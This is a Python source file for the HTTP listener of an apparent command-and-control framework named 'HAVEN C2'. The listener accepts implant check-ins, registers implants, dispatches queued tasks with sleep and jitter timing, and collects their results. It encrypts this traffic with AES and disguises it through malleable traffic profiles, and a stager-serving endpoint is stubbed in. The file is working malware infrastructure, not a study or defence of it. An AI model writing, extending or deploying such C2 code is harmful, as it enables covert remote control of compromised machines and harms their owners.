"""
HTTP Listener — Core C2 communication channel
"""

import asyncio
import json
import time
import logging
from typing import Optional, Dict, Any
from aiohttp import web

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.server import (
    manager,
    crypto,
    C2Profile,
    CONFIG
)


class HTTPListener:
    """HTTP listener with Malleable C2 support"""
    
    def __init__(
        self,
        name: str,
        host: str = "0.0.0.0",
        port: int = 80,
        profile: Optional[C2Profile] = None,
        uri: str = "/beacon/"
    ):
        self.name = name
        self.host = host
        self.port = port
        self.profile = profile or C2Profile()
        self.uri = uri
        self.running = False
        self._runner: Optional[web.AppRunner] = None
        self._site: Optional[web.TCPSite] = None
        self._tasks: Dict[int, asyncio.Task] = {}
    
    async def _handle_request(self, request: web.Request) -> web.Response:
        """Handle incoming HTTP request"""
        path = request.path
        method = request.method
        
        # Extract implant ID from path
        implant_id = None
        if path.startswith(self.uri):
            parts = path[len(self.uri):].split("/")
            if parts and parts[0]:
                implant_id = parts[0]
        
        if not implant_id:
            return web.Response(text="HAVEN C2", status=404)
        
        # Update last seen
        manager.update_last_seen(implant_id)
        
        if method == "GET":
            return await self._handle_get(implant_id)
        elif method == "POST":
            return await self._handle_post(implant_id, request)
        elif method == "OPTIONS":
            return self._handle_options()
        else:
            return web.Response(status=405)
    
    def _handle_options(self) -> web.Response:
        """Handle OPTIONS for CORS"""
        return web.Response(
            status=200,
            headers={
                "Access-Control-Allow-Origin": "*",
                "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
                "Access-Control-Allow-Headers": "Content-Type, User-Agent"
            }
        )
    
    async def _handle_get(self, implant_id: str) -> web.Response:
        """Handle GET request (check-in)"""
        implant = manager.get(implant_id)
        if not implant:
            return web.Response(text="UNREGISTERED", status=400)
        
        tasks = manager.get_pending_tasks(implant_id)
        response = {
            "tasks": tasks,
            "sleep": implant["sleep"],
            "jitter": implant["jitter"],
            "timestamp": int(time.time()),
            "config": {
                "encryption": CONFIG.get("encryption", "aes"),
                "version": "3.0"
            }
        }
        
        try:
            json_data = json.dumps(response).encode()
            encrypted = crypto.encrypt_aes(json_data)
            transformed = self.profile.transform(encrypted, "outbound")
        except Exception as e:
            logging.error(f"Encryption error: {e}")
            return web.Response(status=500)
        
        headers = self.profile.get_headers()
        headers["Content-Type"] = "application/octet-stream"
        headers["Cache-Control"] = "no-cache, no-store, must-revalidate"
        headers["Pragma"] = "no-cache"
        
        return web.Response(
            body=transformed,
            headers=headers
        )
    
    async def _handle_post(self, implant_id: str, request: web.Request) -> web.Response:
        """Handle POST request (task results)"""
        try:
            data = await request.read()
            if not data:
                return web.Response(status=400)
            
            # Untransform and decrypt
            untransformed = self.profile.untransform(data)
            decrypted = crypto.decrypt_aes(untransformed)
            request_data = json.loads(decrypted.decode())
            
            # Handle registration
            if "register" in request_data:
                manager.register(request_data["register"])
                manager.log("INFO", "HTTP", f"Implant {implant_id} registered")
                return web.Response(text="OK")
            
            # Handle task result
            if "task_id" in request_data:
                if "result" in request_data:
                    manager.complete_task(
                        request_data["task_id"],
                        request_data["result"],
                        request_data.get("error")
                    )
                    manager.log(
                        "DEBUG", "HTTP",
                        f"Task {request_data['task_id']} completed for {implant_id}"
                    )
            
            # Get next tasks
            implant = manager.get(implant_id)
            if not implant:
                return web.Response(status=400)
            
            tasks = manager.get_pending_tasks(implant_id)
            response = {
                "tasks": tasks,
                "sleep": implant["sleep"],
                "jitter": implant["jitter"],
                "timestamp": int(time.time())
            }
            
            json_data = json.dumps(response).encode()
            encrypted = crypto.encrypt_aes(json_data)
            transformed = self.profile.transform(encrypted, "outbound")
            
            headers = self.profile.get_headers()
            headers["Content-Type"] = "application/octet-stream"
            headers["Cache-Control"] = "no-cache"
            
            return web.Response(
                body=transformed,
                headers=headers
            )
            
        except json.JSONDecodeError as e:
            logging.error(f"JSON decode error: {e}")
            return web.Response(status=400)
        except Exception as e:
            logging.error(f"HTTP POST error: {e}")
            return web.Response(status=500)
    
    async def _handle_stager(self, request: web.Request) -> web.Response:
        """Serve stager payload"""
        # This would serve a staged payload
        return web.Response(status=404)
    
    async def start(self):
        """Start the listener"""
        self.running = True
        app = web.Application()
        app.router.add_route("*", f"{self.uri}{{tail:.*}}", self._handle_request)
        app.router.add_get(f"{self.uri}stager", self._handle_stager)
        
        self._runner = web.AppRunner(app)
        await self._runner.setup()
        self._site = web.TCPSite(self._runner, self.host, self.port)
        await self._site.start()
        
        logging.info(f"[+] HTTP listener '{self.name}' on {self.host}:{self.port}")
    
    async def stop(self):
        """Stop the listener"""
        self.running = False
        if self._site:
            await self._site.stop()
        if self._runner:
            await self._runner.cleanup()
        logging.info(f"[-] HTTP listener '{self.name}' stopped")
    
    def is_running(self) -> bool:
        """Check if listener is running"""
        return self.running
    
    def get_info(self) -> Dict[str, Any]:
        """Get listener information"""
        return {
            "name": self.name,
            "protocol": "http",
            "host": self.host,
            "port": self.port,
            "uri": self.uri,
            "running": self.running,
            "profile": self.profile.profile.get("name", "default")
        }
